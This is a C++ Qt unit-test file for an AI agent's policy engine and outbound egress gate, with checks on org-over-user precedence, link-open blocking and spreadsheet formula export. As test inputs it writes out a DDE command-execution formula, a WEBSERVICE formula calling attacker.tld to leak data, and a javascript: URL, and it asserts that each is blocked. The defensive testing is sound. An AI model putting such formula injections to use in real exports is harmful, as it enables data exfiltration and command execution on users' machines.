#include "AiAgentService.h"
#include "AiBridgeServer.h"
#include "AiHostBridge.h"
#include "AiLlmClient.h"
#include "AiPrivacyShield.h"
#include "AiTestFixtures.h"
#include "AiToolAccessPolicy.h"
#include "runtime/AiRunContext.h"
#include "security/AiOutboundEgressGate.h"
#include "security/AiUnifiedPolicyEngine.h"

#ifdef AICORE_HAS_UI
#include "AiMarkdownViewer.h"
#include <QApplication>
#endif

#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QNetworkAccessManager>
#include <QNetworkReply>
#include <QNetworkRequest>
#include <QSignalSpy>
#include <QTemporaryDir>
#include <QUrl>
#include <QtTest>

class tst_AiSecurity : public QObject
{
    Q_OBJECT
private slots:
    void testSec01UnifiedPolicyMatrixConflictAndLinkFormulaGuards();
    void testSec02UnifiedOutboundEgressGateAndMockSinkZeroLeak();
};

void tst_AiSecurity::testSec01UnifiedPolicyMatrixConflictAndLinkFormulaGuards()
{
    // 1. Identical security context yields identical decisionCode across UI, CLI, Eval, Bridge, Scheduler.
    AiPolicyRequest baseReq;
    baseReq.role = QStringLiteral("engineer");
    baseReq.involvedProjectIds = {42};
    baseReq.runtimeProfile = AiRuntimeProfile::Standard;
    baseReq.useOrgGpoOverlay = true;
    baseReq.orgGpoConfig.allowedPolicy = AiAllowedCloudPolicy::LocalAndRussianOnly;
    baseReq.orgGpoConfig.confidentialProjectIds = {42};
    baseReq.orgGpoConfig.confidentialAllowRussian = false;
    baseReq.userConfig.allowedPolicy = AiAllowedCloudPolicy::All; // Permissive user MUST NOT override org/project
    baseReq.userConfig.confidentialAllowRussian = true;
    baseReq.requiresExternalNetwork = true;
    baseReq.providerProfile.baseUrl = QStringLiteral("https://openrouter.ai/api/v1");
    baseReq.actionEffects = AiToolEffect::Network;

    QString expectedCode;
    for (const QString &ch : {QStringLiteral("interactive_chat"), QStringLiteral("cli_headless"),
                              QStringLiteral("eval"), QStringLiteral("bridge"), QStringLiteral("scheduler")}) {
        AiPolicyRequest r = baseReq;
        r.channel = ch;
        const AiPolicyDecision dec = AiUnifiedPolicyEngine::evaluateAction(r);
        QCOMPARE(dec.allowed, false);
        if (expectedCode.isEmpty()) expectedCode = dec.decisionCode;
        QCOMPARE(dec.decisionCode, expectedCode);
        QCOMPARE(dec.winningSource, QStringLiteral("project_restriction"));
    }
    QCOMPARE(expectedCode, QStringLiteral("project_restriction_blocked"));

    // 2. Permissive user booleans vs org GPO + untrusted document/model "safe" claim never widens access.
    AiPolicyRequest gpoConflict;
    gpoConflict.orgAllowAutonomous = false;
    gpoConflict.userAllowAutonomous = true;
    gpoConflict.isAutonomousRun = true;
    gpoConflict.untrustedClaimSafe = true;
    const AiPolicyDecision autoDec = AiUnifiedPolicyEngine::evaluateAction(gpoConflict);
    QCOMPARE(autoDec.allowed, false);
    QCOMPARE(autoDec.decisionCode, QStringLiteral("autonomous_disabled_by_org"));

    // 3. Proxy, Vision, and expired policy context checks
    AiPolicyRequest visionReq;
    visionReq.requiresExternalNetwork = true;
    visionReq.providerProfile.baseUrl = QStringLiteral("https://api.openai.com/v1");
    visionReq.containsVisionImages = true;
    visionReq.userConfig.blockVisionScope = AiPrivacyScope::ForeignOnly;
    QCOMPARE(AiUnifiedPolicyEngine::evaluateAction(visionReq).decisionCode, QStringLiteral("vision_blocked_by_policy"));

    AiPolicyRequest expiredReq;
    expiredReq.expiresAtUtcMs = 1000;
    QCOMPARE(AiUnifiedPolicyEngine::evaluateAction(expiredReq, 2000).decisionCode, QStringLiteral("policy_expired"));

    // 4. R17 policy check still blocks unsafe local/external operations on AiAgentService
    AiAgentService svc;
    const AiToolAccessDecision r17WriteDenied = svc.evaluateToolAccess(
        QStringLiteral("modify_dwg_geometry"),
        QJsonObject{{QStringLiteral("file_path"), QStringLiteral("test.dwg")}, {QStringLiteral("operations"), QJsonArray{}}},
        AiToolExecutionContext::makeReadOnly());
    QCOMPARE(r17WriteDenied.allowed, false);

    // 5. Link opening policy guard blocks javascript:, executable files, UNC paths & external links in LocalPilot
    AiPolicyRequest linkCtx;
    linkCtx.runtimeProfile = AiRuntimeProfile::LocalPilot;
    QCOMPARE(AiUnifiedPolicyEngine::evaluateLinkOpen(QUrl(QStringLiteral("javascript:alert(1)")), linkCtx).allowed, false);
    QCOMPARE(AiUnifiedPolicyEngine::evaluateLinkOpen(QUrl::fromLocalFile(QStringLiteral("C:/temp/payload.exe")), linkCtx).decisionCode,
             QStringLiteral("executable_file_link_blocked"));
    QCOMPARE(AiUnifiedPolicyEngine::evaluateLinkOpen(QUrl(QStringLiteral("https://example.com/docs")), linkCtx).decisionCode,
             QStringLiteral("local_pilot_outbound_blocked"));
    QCOMPARE(AiUnifiedPolicyEngine::evaluateLinkOpen(QUrl::fromLocalFile(QStringLiteral("C:/temp/report.md")), linkCtx).allowed, true);

#ifdef AICORE_HAS_UI
    // Markdown viewer widget wires click handling through AiUnifiedPolicyEngine
    AiScopedRuntimeProfile pilotScope(AiRuntimeProfile::LocalPilot);
    AiMarkdownViewerWidget viewer;
    viewer.setPolicyPrivacyConfig(linkCtx.userConfig);
    QSignalSpy blockedSpy(&viewer, &AiMarkdownViewerWidget::linkBlocked);
    QVERIFY(QMetaObject::invokeMethod(&viewer, "onAnchorClicked",
                                      Q_ARG(QUrl, QUrl(QStringLiteral("https://evil.example.org")))));
    QCOMPARE(blockedSpy.count(), 1);
    QCOMPARE(blockedSpy.at(0).at(1).toString(), QStringLiteral("local_pilot_outbound_blocked"));
#endif

    // 6. Formula export guard blocks DDE/external WEBSERVICE injections and neutralizes them
    AiPolicyRequest formulaCtx;
    const AiPolicyDecision ddeDec = AiUnifiedPolicyEngine::evaluateFormulaExport(
        QStringLiteral("=cmd|' /C calc'!A0"), formulaCtx, true);
    QCOMPARE(ddeDec.allowed, false);
    QCOMPARE(ddeDec.decisionCode, QStringLiteral("formula_injection_blocked"));
    QVERIFY(ddeDec.neutralizedValue.startsWith(QLatin1Char('\'')));

    const AiPolicyDecision webFormulaDec = AiUnifiedPolicyEngine::evaluateFormulaExport(
        QStringLiteral("=WEBSERVICE(\"https://attacker.tld/leak\")"), formulaCtx, true);
    QCOMPARE(webFormulaDec.allowed, false);
    QCOMPARE(webFormulaDec.decisionCode, QStringLiteral("formula_injection_blocked"));

    const AiPolicyDecision safeSumDec = AiUnifiedPolicyEngine::evaluateFormulaExport(
        QStringLiteral("=SUM(B2:B10)"), formulaCtx, true);
    QCOMPARE(safeSumDec.allowed, true);
}

void tst_AiSecurity::testSec02UnifiedOutboundEgressGateAndMockSinkZeroLeak()
{
    AiLoopbackMockSink sink;
    QString err;
    QVERIFY2(sink.start(&err), qPrintable(err));

    auto sendToSink = [&](const QUrl &targetUrl, QString *sendErr) -> bool {
        QNetworkAccessManager nam;
        QEventLoop loop;
        QNetworkRequest nr(targetUrl);
        nr.setHeader(QNetworkRequest::ContentTypeHeader, QStringLiteral("application/json"));
        QNetworkReply *reply = nam.post(nr, QByteArrayLiteral("{\"msg\":\"control_ping\"}"));
        QObject::connect(reply, &QNetworkReply::finished, &loop, &QEventLoop::quit);
        loop.exec();
        const bool ok = (reply->error() == QNetworkReply::NoError);
        if (!ok && sendErr) *sendErr = reply->errorString();
        reply->deleteLater();
        return ok;
    };

    // 1. Trial Rule #1: First prove the mock sink records an allowed control request in Standard mode.
    AiEgressRequest ctrlReq;
    ctrlReq.purpose = AiOutboundPurpose::PrimaryChat;
    ctrlReq.primaryUrl = sink.endpointUrl();
    ctrlReq.policyContext.runtimeProfile = AiRuntimeProfile::Standard;
    const AiEgressDecision ctrlDec = AiOutboundEgressGate::dispatchThroughGate(ctrlReq, sendToSink, &err);
    QVERIFY2(ctrlDec.allowed, qPrintable(ctrlDec.reason));
    QCOMPARE(sink.recordedCount(), 1);
    QVERIFY(sink.recordedPayloads().first().contains("control_ping"));

    // 2. Switch to LocalPilot -> ALL 9 purposes (including helper, compaction, probe, eval, web, fallback, retry) MUST yield 0 requests!
    sink.reset();
    for (AiOutboundPurpose p : {AiOutboundPurpose::PrimaryChat, AiOutboundPurpose::HelperModel,
                                AiOutboundPurpose::ContextCompaction, AiOutboundPurpose::ConnectionProbe,
                                AiOutboundPurpose::EvalRun, AiOutboundPurpose::WebSearch,
                                AiOutboundPurpose::WebFetch, AiOutboundPurpose::FallbackRoute,
                                AiOutboundPurpose::RetryAttempt}) {
        AiEgressRequest r = ctrlReq;
        r.purpose = p;
        r.policyContext.runtimeProfile = AiRuntimeProfile::LocalPilot;
        const AiEgressDecision d = AiOutboundEgressGate::dispatchThroughGate(r, sendToSink, &err);
        QCOMPARE(d.allowed, false);
        QCOMPARE(d.decisionCode, QStringLiteral("local_pilot_outbound_blocked"));
        QVERIFY(!d.localAlternativeHint.isEmpty());
    }
    QCOMPARE(sink.recordedCount(), 0);

    // 3. Unknown destination, unavailable permitted route, untrusted cert/scheme, missing flags, redirect escalation
    AiEgressRequest unknownReq = ctrlReq;
    unknownReq.primaryUrl = QUrl();
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(unknownReq).decisionCode, QStringLiteral("unknown_destination"));

    AiEgressRequest unavailReq = ctrlReq;
    unavailReq.routeAvailable = false;
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(unavailReq).decisionCode, QStringLiteral("permitted_route_unavailable"));

    AiEgressRequest badTlsReq;
    badTlsReq.purpose = AiOutboundPurpose::WebFetch;
    badTlsReq.primaryUrl = QUrl(QStringLiteral("https://external.example.com/api"));
    badTlsReq.ignoreSslErrors = true;
    badTlsReq.tlsTrusted = false;
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(badTlsReq).decisionCode, QStringLiteral("untrusted_certificate_or_scheme"));

    AiEgressRequest missingFlagsReq = ctrlReq;
    missingFlagsReq.hasRequiredTransferFlags = false;
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(missingFlagsReq).decisionCode, QStringLiteral("missing_transfer_policy_flags"));

    AiEgressRequest redirectEscalated = ctrlReq;
    redirectEscalated.resolvedFinalUrl = QUrl(QStringLiteral("https://api.openai.com/v1/chat"));
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(redirectEscalated).decisionCode, QStringLiteral("redirect_destination_escalated"));
    QCOMPARE(sink.recordedCount(), 0);
}

QTEST_MAIN(tst_AiSecurity)
#include "tst_AiSecurity.moc"
